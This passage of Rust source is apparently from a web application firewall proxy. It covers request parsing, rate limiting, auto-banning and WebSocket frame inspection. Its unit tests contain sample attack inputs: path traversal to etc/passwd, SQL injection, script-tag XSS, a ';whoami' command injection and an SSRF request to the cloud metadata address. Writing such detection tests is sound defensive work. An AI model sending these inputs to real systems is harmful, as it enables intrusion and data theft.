                let take = left.min(raw.len() - pos);
                dst.write_all(&raw[pos..pos + take]).await.map_err(|_| 502u16)?;
                pos += take;
                left -= take;
                if pos > 8192 {
                    raw.drain(..pos);
                    pos = 0;
                }
            } else {
                let Ok(Ok(n)) = tokio::time::timeout(Duration::from_secs(15), src.read(&mut tmp)).await else {
                    return Err(408);
                };
                if n == 0 {
                    return Err(400);
                }
                raw.extend_from_slice(&tmp[..n]);
            }
        }
        while raw.len() - pos < 2 {
            let Ok(Ok(n)) = tokio::time::timeout(Duration::from_secs(15), src.read(&mut tmp)).await else {
                return Err(408);
            };
            if n == 0 {
                return Err(400);
            }
            raw.extend_from_slice(&tmp[..n]);
        }
        if &raw[pos..pos + 2] != b"\r\n" {
            return Err(400);
        }
        pos += 2;
        dst.write_all(b"\r\n").await.map_err(|_| 502u16)?;
        sent += chunk_len;
    }
}

#[cfg(test)]
async fn read_chunked_body<R: AsyncRead + Unpin>(
    stream: &mut R,
    leftover: &[u8],
    max_body: usize,
) -> Result<Vec<u8>, u16> {
    let (body, _, done) = read_chunked_prefix(stream, leftover, max_body, max_body).await?;
    if !done {
        return Err(413);
    }
    Ok(body)
}

async fn handle_waf_conn<S: AsyncRead + AsyncWrite + Unpin>(mut client: S, peer: SocketAddr, st: Arc<WafShared>) {
    let mut head_buf = Vec::with_capacity(4096);
    let mut tmp = [0u8; 4096];
    let head_end = loop {
        if head_buf.len() >= MAX_HEAD_BYTES {
            write_http_json(&mut client, 431, "Request Header Fields Too Large", r#"{"error":"headers too large"}"#).await;
            return;
        }
        let Ok(Ok(n)) = tokio::time::timeout(Duration::from_secs(10), client.read(&mut tmp)).await else {
            return;
        };
        if n == 0 {
            return;
        }
        head_buf.extend_from_slice(&tmp[..n]);
        if let Some(pos) = head_buf.windows(4).position(|w| w == b"\r\n\r\n") {
            break pos;
        }
    };

    let head_str = String::from_utf8_lossy(&head_buf[..head_end]).to_string();
    let leftover = &head_buf[head_end + 4..];
    let mut lines = head_str.split("\r\n");
    let Some(req_line) = lines.next() else { return };
    let mut parts = req_line.split_whitespace();
    let (Some(method), Some(uri), Some(version)) = (parts.next(), parts.next(), parts.next()) else {
        write_http_json(&mut client, 400, "Bad Request", r#"{"error":"malformed request line"}"#).await;
        return;
    };

    let mut headers = Vec::new();
    let mut content_len: usize = 0;
    let mut is_chunked = false;
    let mut host = String::new();
    let mut is_ws = false;
    for ln in lines {
        let Some((k, v)) = ln.split_once(':') else { continue };
        let kt = k.trim();
        let vt = v.trim();
        if kt.eq_ignore_ascii_case("host") {
            host = vt.to_string();
        } else if kt.eq_ignore_ascii_case("content-length") {
            content_len = vt.parse::<usize>().unwrap_or(0);
        } else if kt.eq_ignore_ascii_case("transfer-encoding") && vt.to_ascii_lowercase().contains("chunked") {
            is_chunked = true;
        } else if kt.eq_ignore_ascii_case("upgrade") && vt.eq_ignore_ascii_case("websocket") {
            is_ws = true;
        }
        headers.push((kt.to_string(), vt.to_string()));
    }

    let cfg = st.config.read().map(|g| g.clone()).unwrap_or_default();
    let Some(site) = find_site(&cfg.sites, &host).cloned() else {
        write_http_json(&mut client, 404, "Not Found", r#"{"error":"no WAF site configured for host"}"#).await;
        return;
    };

    let max_body = (site.max_body_mb as usize) * 1024 * 1024;
    let mut stream_remaining: usize = 0;
    let mut chunked_rem: Vec<u8> = Vec::new();
    let mut chunk_done = true;
    let body = if is_chunked {
        match read_chunked_prefix(&mut client, leftover, max_body, INSPECT_BODY_BYTES).await {
            Ok((b, rem, done)) => {
                chunked_rem = rem;
                chunk_done = done;
                b
            }
            Err(413) => {
                write_http_json(&mut client, 413, "Payload Too Large", r#"{"error":"chunked body exceeds site limit"}"#).await;
                return;
            }
            Err(408) => {
                write_http_json(&mut client, 408, "Request Timeout", r#"{"error":"chunked body timeout"}"#).await;
                return;
            }
            Err(_) => {
                write_http_json(&mut client, 400, "Bad Request", r#"{"error":"malformed chunked body"}"#).await;
                return;
            }
        }
    } else {
        if content_len > max_body {
            write_http_json(&mut client, 413, "Payload Too Large", r#"{"error":"request body exceeds site limit"}"#).await;
            return;
        }
        // Buffer only first 64 KiB for WAF inspection; stream the remainder straight to upstream.
        let want_buf = content_len.min(INSPECT_BODY_BYTES);
        let mut buf = Vec::with_capacity(want_buf);
        let take_left = leftover.len().min(content_len);
        buf.extend_from_slice(&leftover[..take_left]);
        while buf.len() < want_buf {
            let need = (want_buf - buf.len()).min(tmp.len());
            let Ok(Ok(n)) = tokio::time::timeout(Duration::from_secs(15), client.read(&mut tmp[..need])).await else {
                return;
            };
            if n == 0 {
                break;
            }
            buf.extend_from_slice(&tmp[..n]);
        }
        stream_remaining = content_len.saturating_sub(buf.len());
        buf
    };
    let inspect_len = body.len().min(INSPECT_BODY_BYTES);
    let (body_preview, bad_upload) = extract_inspectable_body(&headers, &body[..inspect_len]);

    let client_ip = resolve_client_ip(peer.ip(), &headers, &cfg.trusted_proxies);
    let now = now_secs();
    let is_whitelisted_ip = client_ip
        .parse::<IpAddr>()
        .ok()
        .map(normalize_ip)
        .map(|ip| cfg.lists.ip_white.iter().any(|e| ip_in_cidr(ip, &e.value)))
        .unwrap_or(false);
    let active_temp_ban = if is_whitelisted_ip {
        None
    } else {
        st.temp_bans.lock().ok().and_then(|mut bans| {
            bans.retain(|_, b| b.expires_at > now);
            bans.get(&client_ip).cloned()
        })
    };

    let geo_hit = st.geoip.read().ok().and_then(|g| lookup_geo(&g, &client_ip));
    let cf_cc = if geo_hit.is_none() {
        resolve_cf_country(peer.ip(), &headers, &cfg.trusted_proxies)
    } else {
        None
    };
    let client_cc = geo_hit.as_ref().map(|g| g.country_code.as_str()).or(cf_cc.as_deref());

    let mut rate_hits: u32 = 0;
    let threat_hit = if is_whitelisted_ip {
        false
    } else if let Ok(ip) = client_ip.parse::<IpAddr>().map(normalize_ip) {
        st.threat_ips.read().ok().is_some_and(|list| list.iter().any(|c| ip_in_cidr(ip, c)))
    } else {
        false
    };
    let mut decision = if let Some(tb) = active_temp_ban {
        WafDecision {
            action: mode_action(&site.mode),
            risk_type: "auto_ban".into(),
            rule_id: "builtin-autoban".into(),
            rule_name: format!("Temporary auto-ban ({} hits)", tb.hits),
            status_code: cfg.block_status,
        }
    } else if threat_hit && site.mode != "off" {
        WafDecision {
            action: mode_action(&site.mode),
            risk_type: "threat_intel".into(),
            rule_id: "builtin-threat-feed".into(),
            rule_name: format!("Threat intel feed IP ({client_ip})"),
            status_code: cfg.block_status,
        }
    } else {
        let req_path = uri.split_once('?').map(|(p, _)| p).unwrap_or(uri);
        let (rate_exceeded, hits) = st
            .rates
            .lock()
            .map(|mut r| {
                let (over_site, h_site) = check_rate_limit_count(&mut r, &site.id, &client_ip, site.rate_limit_rpm, now);
                if let Some(pr) = match_path_rate_limit(&site, req_path) {
                    let key = format!("{}:{}", site.id, pr.path_prefix);
                    let (over_p, h_p) = check_rate_limit_count(&mut r, &key, &client_ip, pr.rpm, now);
                    (over_site || over_p, h_site.max(h_p))
                } else {
                    (over_site, h_site)
                }
            })
            .unwrap_or((false, 0));
        rate_hits = hits;
        evaluate_request(&cfg, &site, &client_ip, method, uri, &headers, &body_preview, rate_exceeded, client_cc)
    };
    if decision.action == "allow"
        && decision.rule_id.is_empty()
        && site.mode != "off"
        && !is_whitelisted_ip
        && !site_rule_disabled(&site, "upload")
    {
        if let Some(fname) = bad_upload {
            decision = WafDecision {
                action: mode_action(&site.mode),
                risk_type: "upload".into(),
                rule_id: "builtin-upload".into(),
                rule_name: format!("Blocked upload filename ({fname})"),
                status_code: cfg.block_status,
            };
        }
    }
    let accept_html = headers
        .iter()
        .any(|(k, v)| k.eq_ignore_ascii_case("accept") && v.to_ascii_lowercase().contains("text/html"));
    let mut send_challenge = false;
    if decision.risk_type == "cc"
        && decision.action == "block"
        && cfg.challenge_on_cc
        && method.eq_ignore_ascii_case("GET")
        && accept_html
    {
        if verify_challenge_cookie(&headers, &client_ip, now) {
            if post_challenge_cc_allowed(rate_hits, site.rate_limit_rpm) {
                decision.action = "allow".into();
            } else {
                decision.rule_name = format!("Post-challenge rate cap ({}x {}/min)", 3, site.rate_limit_rpm);
            }
        } else {
            send_challenge = true;
            decision.action = "log".into();
            decision.rule_id = "builtin-cc-challenge".into();
            decision.rule_name = format!("JS challenge issued ({}/min)", site.rate_limit_rpm);
        }
    }

    if decision.action == "block" && decision.risk_type != "auto_ban" && !is_whitelisted_ip {
        let maybe_ban = if let (Ok(mut strikes), Ok(mut bans)) = (st.strikes.lock(), st.temp_bans.lock()) {
            record_strike_and_maybe_autoban(
                &mut strikes,
                &mut bans,
                &client_ip,
                &decision.risk_type,
                cfg.auto_ban_threshold,
                cfg.auto_ban_minutes,
                now,
            )
        } else {
            None
        };
        if let Some(ban) = maybe_ban {
            if let Ok(bans) = st.temp_bans.lock() {
                save_temp_bans_disk(&bans);
                if cfg.auto_ban_sync_nft {
                    sync_waf_ban_nft(&cfg, &bans);
                }
            }
            if cfg.alerts_enabled {
                let send = st
                    .alert_ts
                    .lock()
                    .map(|mut m| should_send_alert(&mut m, &format!("autoban:{client_ip}"), cfg.alert_cooldown_secs, now))
                    .unwrap_or(false);
                if send {
                    let title = format!("Cero WAF Auto-Ban: {client_ip}");
                    let msg = format!("IP {client_ip} ({}) auto-banned for {} min after {} hits (last: {}) on {host}",
                        client_cc.unwrap_or("-"), cfg.auto_ban_minutes, ban.hits, decision.risk_type);
                    tokio::spawn(async move {
                        let _ = crate::system::dispatch_notification(&title, &msg).await;
                    });
                }
            }
        }
    }

    if let Ok(mut s) = st.stats.lock() {
        s.total_requests = s.total_requests.saturating_add(1);
        *s.per_site_requests.entry(site.id.clone()).or_insert(0) += 1;
        if decision.action == "block" {
            s.blocked_requests = s.blocked_requests.saturating_add(1);
            *s.per_site_blocked.entry(site.id.clone()).or_insert(0) += 1;
        } else if decision.action == "log" {
            s.logged_requests = s.logged_requests.saturating_add(1);
        }
        if s.total_requests % 25 == 0 || decision.action != "allow" {
            save_stats_disk(&s);
        }
    }

    if decision.action == "block" || decision.action == "log" {
        let geo = geo_hit.clone();
        let ua = headers
            .iter()
            .find(|(k, _)| k.eq_ignore_ascii_case("user-agent"))
            .map(|(_, v)| v.chars().take(180).collect::<String>())
            .unwrap_or_default();
        let ev = WafEvent {
            ts: now,
            client_ip: client_ip.clone(),
            country: geo
                .as_ref()
                .map(|g| g.country_code.clone())
                .or_else(|| cf_cc.clone())
                .unwrap_or_default(),
            country_name: geo
                .as_ref()
                .map(|g| g.country_name.clone())
                .or_else(|| cf_cc.clone())
                .unwrap_or_default(),
            lat: geo.as_ref().map(|g| g.lat),
            lon: geo.as_ref().map(|g| g.lon),
            host: host.clone(),
            method: method.into(),
            uri: uri.chars().take(512).collect(),
            risk_type: decision.risk_type.clone(),
            rule_id: decision.rule_id.clone(),
            rule_name: decision.rule_name.clone(),
            action: if decision.action == "block" { "blocked".into() } else { "logged".into() },
            site_id: site.id.clone(),
            ua,
        };
        record_event(ev, cfg.max_events);
    }

    if send_challenge {
        write_challenge_html(&mut client, &make_challenge_cookie(&client_ip, now)).await;
        return;
    }

    if decision.action == "block" {
        if decision.status_code == 444 {
            return;
        }
        let reason = match decision.status_code {
            405 => "Method Not Allowed",
            429 => "Too Many Requests",
            406 => "Not Acceptable",
            400 => "Bad Request",
            _ => "Forbidden",
        };
        let msg = serde_json::json!({
            "error": "Blocked by Cero VE WAF",
            "rule": decision.rule_id,
            "risk": decision.risk_type,
        })
        .to_string();
        write_http_json(&mut client, decision.status_code, reason, &msg).await;
        return;
    }

    let upstream_target = site.upstream.trim_start_matches("http://");
    let Ok(Ok(mut upstream)) = tokio::time::timeout(Duration::from_secs(10), TcpStream::connect(upstream_target)).await else {
        write_http_json(&mut client, 502, "Bad Gateway", r#"{"error":"upstream unreachable"}"#).await;
        return;
    };

    let mut out_head = format!("{method} {uri} {version}\r\n");
    for (k, v) in &headers {
        if k.eq_ignore_ascii_case("x-real-ip")
            || (is_chunked && (k.eq_ignore_ascii_case("transfer-encoding") || k.eq_ignore_ascii_case("content-length")))
            || (!is_ws && k.eq_ignore_ascii_case("connection"))
        {
            continue;
        }
        out_head.push_str(&format!("{k}: {v}\r\n"));
    }
    if is_chunked {
        if chunk_done {
            out_head.push_str(&format!("Content-Length: {}\r\n", body.len()));
        } else {
            out_head.push_str("Transfer-Encoding: chunked\r\n");
        }
    }
    out_head.push_str(&format!("X-Real-IP: {client_ip}\r\n"));
    if !headers.iter().any(|(k, _)| k.eq_ignore_ascii_case("x-forwarded-for")) {
        out_head.push_str(&format!("X-Forwarded-For: {client_ip}\r\n"));
    }
    out_head.push_str("X-Cero-WAF: 1\r\n");
    if !is_ws {
        out_head.push_str("Connection: close\r\n");
    }
    out_head.push_str("\r\n");

    if upstream.write_all(out_head.as_bytes()).await.is_err() {
        return;
    }
    if is_chunked && !chunk_done {
        if !body.is_empty() && write_chunk(&mut upstream, &body).await.is_err() {
            return;
        }
        if let Err(code) = stream_chunked_tail(&mut client, &mut upstream, &chunked_rem, body.len(), max_body).await {
            if code == 413 {
                write_http_json(&mut client, 413, "Payload Too Large", r#"{"error":"chunked body exceeds site limit"}"#).await;
            }
            return;
        }
    } else {
        if !body.is_empty() && upstream.write_all(&body).await.is_err() {
            return;
        }
        if stream_remaining > 0 {
            let mut reader = (&mut client).take(stream_remaining as u64);
            if tokio::io::copy(&mut reader, &mut upstream).await.is_err() {
                return;
            }
        }
    }

    let inspect_resp = !is_ws
        && site.mode != "off"
        && ((cfg.rules.response_leak_check && !site_rule_disabled(&site, "leak"))
            || (cfg.bruteforce_enabled && method.eq_ignore_ascii_case("POST") && !site_rule_disabled(&site, "bruteforce")));
    if inspect_resp {
        let mut rbuf = Vec::with_capacity(8192);
        let mut rtmp = [0u8; 4096];
        let head_end = loop {
            if rbuf.len() >= MAX_HEAD_BYTES {
                break None;
            }
            match tokio::time::timeout(Duration::from_secs(15), upstream.read(&mut rtmp)).await {
                Ok(Ok(0)) | Err(_) => break None,
                Ok(Ok(n)) => {
                    rbuf.extend_from_slice(&rtmp[..n]);
                    if let Some(p) = rbuf.windows(4).position(|w| w == b"\r\n\r\n") {
                        break Some(p);
                    }
                }
                Ok(Err(_)) => return,
            }
        };
        if let Some(pos) = head_end {
            let rhead_raw = String::from_utf8_lossy(&rbuf[..pos]);
            let status_code = rhead_raw
                .lines()
                .next()
                .and_then(|l| l.split_whitespace().nth(1))
                .and_then(|s| s.parse::<u16>().ok())
                .unwrap_or(200);
            if cfg.bruteforce_enabled
                && method.eq_ignore_ascii_case("POST")
                && matches!(status_code, 401 | 403)
                && !is_whitelisted_ip
                && !site_rule_disabled(&site, "bruteforce")
            {
                let maybe_bf = if let (Ok(mut strikes), Ok(mut bans)) = (st.strikes.lock(), st.temp_bans.lock()) {
                    record_strike_and_maybe_autoban(
                        &mut strikes,
                        &mut bans,
                        &client_ip,
                        "bruteforce",
                        cfg.bruteforce_threshold,
                        cfg.auto_ban_minutes,
                        now,
                    )
                } else {
                    None
                };
                if let Some(ban) = maybe_bf {
                    if let Ok(bans) = st.temp_bans.lock() {
                        save_temp_bans_disk(&bans);
                        if cfg.auto_ban_sync_nft {
                            sync_waf_ban_nft(&cfg, &bans);
                        }
                    }
                    let ev = WafEvent {
                        ts: now,
                        client_ip: client_ip.clone(),
                        country: geo_hit.as_ref().map(|g| g.country_code.clone()).unwrap_or_default(),
                        country_name: geo_hit.as_ref().map(|g| g.country_name.clone()).unwrap_or_default(),
                        lat: geo_hit.as_ref().map(|g| g.lat),
                        lon: geo_hit.as_ref().map(|g| g.lon),
                        host: host.clone(),
                        method: method.into(),
                        uri: uri.chars().take(512).collect(),
                        risk_type: "bruteforce".into(),
                        rule_id: "builtin-bruteforce".into(),
                        rule_name: format!("POST brute-force ({}x HTTP {status_code})", ban.hits),
                        action: "blocked".into(),
                        site_id: site.id.clone(),
                        ua: String::new(),
                    };
                    record_event(ev, cfg.max_events);
                }
            }
            let rhead = rhead_raw.to_ascii_lowercase();
            let is_text = rhead.contains("content-type: text/")
                || rhead.contains("content-type: application/json")
                || rhead.contains("content-type: application/xml");
            if cfg.rules.response_leak_check && !site_rule_disabled(&site, "leak") && is_text {
                let target_preview = pos + 4 + 8192;
                while rbuf.len() < target_preview {
                    match tokio::time::timeout(Duration::from_millis(120), upstream.read(&mut rtmp)).await {
                        Ok(Ok(n)) if n > 0 => rbuf.extend_from_slice(&rtmp[..n]),
                        _ => break,
                    }
                }
                let preview = String::from_utf8_lossy(&rbuf[pos + 4..rbuf.len().min(target_preview)]);
                if let Some(sig) = detect_response_leak(&preview) {
                    let act = mode_action(&site.mode);
                    let ev = WafEvent {
                        ts: now,
                        client_ip: client_ip.clone(),
                        country: geo_hit.as_ref().map(|g| g.country_code.clone()).unwrap_or_default(),
                        country_name: geo_hit.as_ref().map(|g| g.country_name.clone()).unwrap_or_default(),
                        lat: geo_hit.as_ref().map(|g| g.lat),
                        lon: geo_hit.as_ref().map(|g| g.lon),
                        host: host.clone(),
                        method: method.into(),
                        uri: uri.chars().take(512).collect(),
                        risk_type: "leak".into(),
                        rule_id: "builtin-leak".into(),
                        rule_name: format!("Response leak ({sig})"),
                        action: if act == "block" { "blocked".into() } else { "logged".into() },
                        site_id: site.id.clone(),
                        ua: String::new(),
                    };
                    record_event(ev, cfg.max_events);
                    if cfg.alerts_enabled {
                        let send = st
                            .alert_ts
                            .lock()
                            .map(|mut m| should_send_alert(&mut m, &format!("leak:{}", site.id), cfg.alert_cooldown_secs, now))
                            .unwrap_or(false);
                        if send {
                            let title = format!("Cero WAF Response Leak: {host}");
                            let msg = format!("Detected '{sig}' in response from {host}{uri} (action: {act})");
                            tokio::spawn(async move {
                                let _ = crate::system::dispatch_notification(&title, &msg).await;
                            });
                        }
                    }
                    if act == "block" {
                        write_http_json(&mut client, 500, "Internal Server Error", r#"{"error":"Internal server error"}"#).await;
                        return;
                    }
                }
            }
            if !is_ws && site.mode != "off" && (cfg.security_headers_enabled || cfg.strip_server_headers || !site.csp.is_empty()) {
                let is_https = cfg.tls_enabled
                    || headers.iter().any(|(k, v)| k.eq_ignore_ascii_case("x-forwarded-proto") && v.eq_ignore_ascii_case("https"));
                rbuf = harden_response_headers(&rbuf, pos, is_https, cfg.security_headers_enabled, cfg.strip_server_headers, &site.csp);
            }
        }
        if !rbuf.is_empty() && client.write_all(&rbuf).await.is_err() {
            return;
        }
    }

    if is_ws && site.mode != "off" {
        let client_cc_owned = client_cc.map(|s| s.to_string());
        proxy_ws_inspected(
            client,
            upstream,
            cfg,
            site,
            client_ip,
            host,
            uri.to_string(),
            headers,
            geo_hit,
            client_cc_owned,
            now,
        )
        .await;
        return;
    }

    let _ = copy_bidirectional(&mut client, &mut upstream).await;
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct WsFrameHeader {
    opcode: u8,
    masked: bool,
    mask_key: [u8; 4],
    header_len: usize,
    payload_len: usize,
}

fn parse_ws_frame_header(buf: &[u8]) -> Option<WsFrameHeader> {
    if buf.len() < 2 {
        return None;
    }
    let opcode = buf[0] & 0x0F;
    let masked = (buf[1] & 0x80) != 0;
    let mut len = (buf[1] & 0x7F) as usize;
    let mut pos = 2usize;
    if len == 126 {
        if buf.len() < 4 {
            return None;
        }
        len = u16::from_be_bytes([buf[2], buf[3]]) as usize;
        pos = 4;
    } else if len == 127 {
        if buf.len() < 10 {
            return None;
        }
        let wide = u64::from_be_bytes([buf[2], buf[3], buf[4], buf[5], buf[6], buf[7], buf[8], buf[9]]);
        len = usize::try_from(wide).unwrap_or(usize::MAX);
        pos = 10;
    }
    let mask_key = if masked {
        if buf.len() < pos + 4 {
            return None;
        }
        let k = [buf[pos], buf[pos + 1], buf[pos + 2], buf[pos + 3]];
        pos += 4;
        k
    } else {
        [0u8; 4]
    };
    Some(WsFrameHeader { opcode, masked, mask_key, header_len: pos, payload_len: len })
}

fn unmask_ws_payload(data: &[u8], mask_key: [u8; 4]) -> Vec<u8> {
    data.iter().enumerate().map(|(i, b)| b ^ mask_key[i % 4]).collect()
}

#[allow(clippy::too_many_arguments)]
async fn proxy_ws_inspected<C, U>(
    client: C,
    upstream: U,
    cfg: WafConfig,
    site: WafSite,
    client_ip: String,
    host: String,
    uri: String,
    headers: Vec<(String, String)>,
    geo_hit: Option<WafGeoEntry>,
    client_cc: Option<String>,
    now: u64,
) where
    C: AsyncRead + AsyncWrite + Unpin,
    U: AsyncRead + AsyncWrite + Unpin,
{
    let (mut cr, mut cw) = tokio::io::split(client);
    let (mut ur, mut uw) = tokio::io::split(upstream);

    // Wait for upstream handshake response before inspecting RFC 6455 frames.
    let mut hbuf = Vec::with_capacity(1024);
    let mut tmp = [0u8; 4096];
    let head_end = loop {
        if hbuf.len() >= MAX_HEAD_BYTES {
            break None;
        }
        match tokio::time::timeout(Duration::from_secs(15), ur.read(&mut tmp)).await {
            Ok(Ok(0)) | Ok(Err(_)) | Err(_) => return,
            Ok(Ok(n)) => {
                hbuf.extend_from_slice(&tmp[..n]);
                if let Some(p) = hbuf.windows(4).position(|w| w == b"\r\n\r\n") {
                    break Some(p);
                }
            }
        }
    };
    if cw.write_all(&hbuf).await.is_err() {
        return;
    }
    let is_101 = head_end
        .and_then(|p| hbuf[..p].split(|&b| b == b'\n').next())
        .map(|ln| {
            let s = String::from_utf8_lossy(ln);
            s.contains(" 101 ") || s.trim_end().ends_with(" 101")
        })
        .unwrap_or(false);
    if !is_101 {
        let _ = tokio::select! {
            _ = tokio::io::copy(&mut cr, &mut uw) => {},
            _ = tokio::io::copy(&mut ur, &mut cw) => {},
        };
        return;
    }

    let c2u = async {
        let mut buf = Vec::with_capacity(4096);
        let mut ctmp = [0u8; 4096];
        loop {
            while let Some(hdr) = parse_ws_frame_header(&buf) {
                if hdr.payload_len > INSPECT_BODY_BYTES {
                    let hlen = hdr.header_len;
                    if uw.write_all(&buf[..hlen]).await.is_err() {
                        return false;
                    }
                    buf.drain(..hlen);
                    let mut left = hdr.payload_len;
                    while left > 0 {
                        if !buf.is_empty() {
                            let take = left.min(buf.len());
                            if uw.write_all(&buf[..take]).await.is_err() {
                                return false;
                            }
                            buf.drain(..take);
                            left -= take;
                        } else {
                            let want = left.min(ctmp.len());
                            match cr.read(&mut ctmp[..want]).await {
                                Ok(0) | Err(_) => return false,
                                Ok(n) => {
                                    if uw.write_all(&ctmp[..n]).await.is_err() {
                                        return false;
                                    }
                                    left -= n;
                                }
                            }
                        }
                    }
                    continue;
                }
                let Some(total) = hdr.header_len.checked_add(hdr.payload_len) else {
                    return false;
                };
                if buf.len() < total {
                    break;
                }
                if hdr.opcode == 0x1 && hdr.masked {
                    let plain = unmask_ws_payload(&buf[hdr.header_len..total], hdr.mask_key);
                    let text = String::from_utf8_lossy(&plain);
                    let dec = evaluate_request(
                        &cfg,
                        &site,
                        &client_ip,
                        "WS",
                        &uri,
                        &headers,
                        &text,
                        false,
                        client_cc.as_deref(),
                    );
                    if dec.action == "block" || dec.action == "log" {
                        let ev = WafEvent {
                            ts: now_secs().max(now),
                            client_ip: client_ip.clone(),
                            country: geo_hit.as_ref().map(|g| g.country_code.clone()).unwrap_or_default(),
                            country_name: geo_hit.as_ref().map(|g| g.country_name.clone()).unwrap_or_default(),
                            lat: geo_hit.as_ref().map(|g| g.lat),
                            lon: geo_hit.as_ref().map(|g| g.lon),
                            host: host.clone(),
                            method: "WS".into(),
                            uri: uri.chars().take(512).collect(),
                            risk_type: dec.risk_type.clone(),
                            rule_id: dec.rule_id.clone(),
                            rule_name: format!("WS frame: {}", dec.rule_name),
                            action: if dec.action == "block" { "blocked".into() } else { "logged".into() },
                            site_id: site.id.clone(),
                            ua: String::new(),
                        };
                        record_event(ev, cfg.max_events);
                        if dec.action == "block" {
                            return true;
                        }
                    }
                }
                if uw.write_all(&buf[..total]).await.is_err() {
                    return false;
                }
                buf.drain(..total);
            }
            match cr.read(&mut ctmp).await {
                Ok(0) | Err(_) => return false,
                Ok(n) => buf.extend_from_slice(&ctmp[..n]),
            }
        }
    };

    let blocked = tokio::select! {
        b = c2u => b,
        _ = tokio::io::copy(&mut ur, &mut cw) => false,
    };
    if blocked {
        // RFC 6455 Close frame with status 1008 (Policy Violation).
        let _ = cw.write_all(&[0x88, 0x02, 0x03, 0xF0]).await;
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn test_site(mode: &str) -> WafSite {
        WafSite {
            id: "s1".into(),
            name: "Web".into(),
            domain: "cerosphere.my.id".into(),
            upstream: "http://172.16.1.253:80".into(),
            mode: mode.into(),
            enabled: true,
            rate_limit_rpm: 60,
            max_body_mb: 16,
            disabled_rules: Vec::new(),
            allow_paths: Vec::new(),
            blocked_countries: Vec::new(),
            allowed_methods: Vec::new(),
            path_rate_limits: Vec::new(),
            csp: String::new(),
            comment: String::new(),
        }
    }

    #[test]
    fn cidr_and_trusted_proxy_ip_resolution() {
        assert!(ip_in_cidr("172.16.1.253".parse().unwrap(), "172.16.0.0/12"));
        assert!(!ip_in_cidr("8.8.8.8".parse().unwrap(), "172.16.0.0/12"));
        assert!(ip_in_cidr("::ffff:192.168.1.5".parse().unwrap(), "192.168.0.0/16"));
        assert!(ip_in_cidr("2001:db8::1".parse().unwrap(), "2001:db8::/32"));

        let trusted = vec!["127.0.0.1/32".into(), "172.16.0.0/12".into()];
        let hdrs = vec![("CF-Connecting-IP".into(), "203.0.113.9".into())];
        // Trusted proxy may pass real visitor IP
        assert_eq!(resolve_client_ip("172.16.1.253".parse().unwrap(), &hdrs, &trusted), "203.0.113.9");
        // Untrusted peer cannot spoof CF-Connecting-IP
        assert_eq!(resolve_client_ip("198.51.100.4".parse().unwrap(), &hdrs, &trusted), "198.51.100.4");
    }

    #[test]
    fn evaluates_encoded_attacks_whitelists_and_modes() {
        let mut cfg = WafConfig::default();
        let site_blk = test_site("block");
        let site_log = test_site("log");
        let site_off = test_site("off");

        // Double-encoded traversal
        let d = evaluate_request(&cfg, &site_blk, "203.0.113.10", "GET", "/dl?f=%252e%252e%252fetc/passwd", &[], "", false, None);
        assert_eq!(d.action, "block");
        assert_eq!(d.risk_type, "lfi");

        // SQLi in log mode logs without blocking
        let d = evaluate_request(&cfg, &site_log, "203.0.113.10", "GET", "/item?id=1%20UNION%20SELECT%201", &[], "", false, None);
        assert_eq!(d.action, "log");
        assert_eq!(d.risk_type, "sqli");

        // XSS in body
        let d = evaluate_request(&cfg, &site_blk, "203.0.113.10", "POST", "/comment", &[], "<script>alert(1)</script>", false, None);
        assert_eq!(d.action, "block");
        assert_eq!(d.risk_type, "xss");

        // RCE + SSRF + scanner UA + CC limit
        assert_eq!(evaluate_request(&cfg, &site_blk, "203.0.113.10", "GET", "/x?c=1;whoami", &[], "", false, None).risk_type, "rce");
        assert_eq!(evaluate_request(&cfg, &site_blk, "203.0.113.10", "GET", "/fetch?u=http://169.254.169.254/", &[], "", false, None).risk_type, "ssrf");
        assert_eq!(evaluate_request(&cfg, &site_blk, "203.0.113.10", "GET", "/", &[("User-Agent".into(), "sqlmap/1.8".into())], "", false, None).risk_type, "scanner");
        assert_eq!(evaluate_request(&cfg, &site_blk, "203.0.113.10", "GET", "/", &[], "", true, None).status_code, 429);

        // Site off allows clean/attack traffic
        assert_eq!(evaluate_request(&cfg, &site_off, "203.0.113.10", "GET", "/?x=union+select+1", &[], "", false, None).action, "allow");

        // IP whitelist overrides blacklist and SQLi
        cfg.lists.ip_black.push(WafListEntry { id: "b1".into(), value: "10.1.2.3/32".into(), comment: "".into(), created_at: 0 });
        assert_eq!(evaluate_request(&cfg, &site_blk, "10.1.2.3", "GET", "/", &[], "", false, None).risk_type, "ip_blacklist");
        cfg.lists.ip_white.push(WafListEntry { id: "w1".into(), value: "10.1.2.0/24".into(), comment: "".into(), created_at: 0 });
        assert_eq!(evaluate_request(&cfg, &site_blk, "10.1.2.3", "GET", "/?q=union+select+1", &[], "", false, None).action, "allow");

        // Clean request passes
        assert_eq!(evaluate_request(&cfg, &site_blk, "203.0.113.20", "GET", "/about?lang=id", &[("User-Agent".into(), "Mozilla/5.0".into())], "", false, None).action, "allow");

        // Stage 2: Geo-block, per-site disabled_rules, allow_paths, response leak & alert cooldown
        let mut s2 = test_site("block");
        s2.disabled_rules = vec!["xss".into()];
        s2.allow_paths = vec!["/admin/editor*".into()];
        s2.blocked_countries = vec!["ZZ".into()];
        assert_eq!(evaluate_request(&cfg, &s2, "203.0.113.20", "POST", "/blog", &[], "<script>1</script>", false, Some("ID")).action, "allow");
        assert_eq!(evaluate_request(&cfg, &s2, "203.0.113.20", "GET", "/admin/editor/save?q=union+select+1", &[], "", false, Some("ID")).action, "allow");
        assert_eq!(evaluate_request(&cfg, &s2, "203.0.113.20", "GET", "/admin/editor/save", &[], "", false, Some("ZZ")).risk_type, "geo_block");
        assert!(detect_response_leak("SQLSTATE[42S02]: Base table not found").is_some());
        assert!(detect_response_leak("{\"ok\":true}").is_none());
        let mut am = HashMap::new();
        assert!(should_send_alert(&mut am, "k", 60, 100));
        assert!(!should_send_alert(&mut am, "k", 60, 120));
        assert!(should_send_alert(&mut am, "k", 60, 161));
    }

    #[test]
    fn validates_upstreams_domains_hosts_and_rate_buckets() {
        assert_eq!(validate_upstream("http://172.16.1.253:8080/").unwrap(), "http://172.16.1.253:8080");
        assert!(validate_upstream("https://172.16.1.253:443").is_err());
        assert!(validate_upstream("http://172.16.1.253:99999").is_err());
        assert!(validate_upstream("http://172.16.1.253/path").is_err());
        assert!(host_matches("*.cerosphere.my.id", "app.cerosphere.my.id"));
        assert!(!host_matches("*.cerosphere.my.id", "cerosphere.my.id"));

        let mut rates = HashMap::new();
        assert!(!check_rate_limit(&mut rates, "s1", "1.2.3.4", 2, 120));
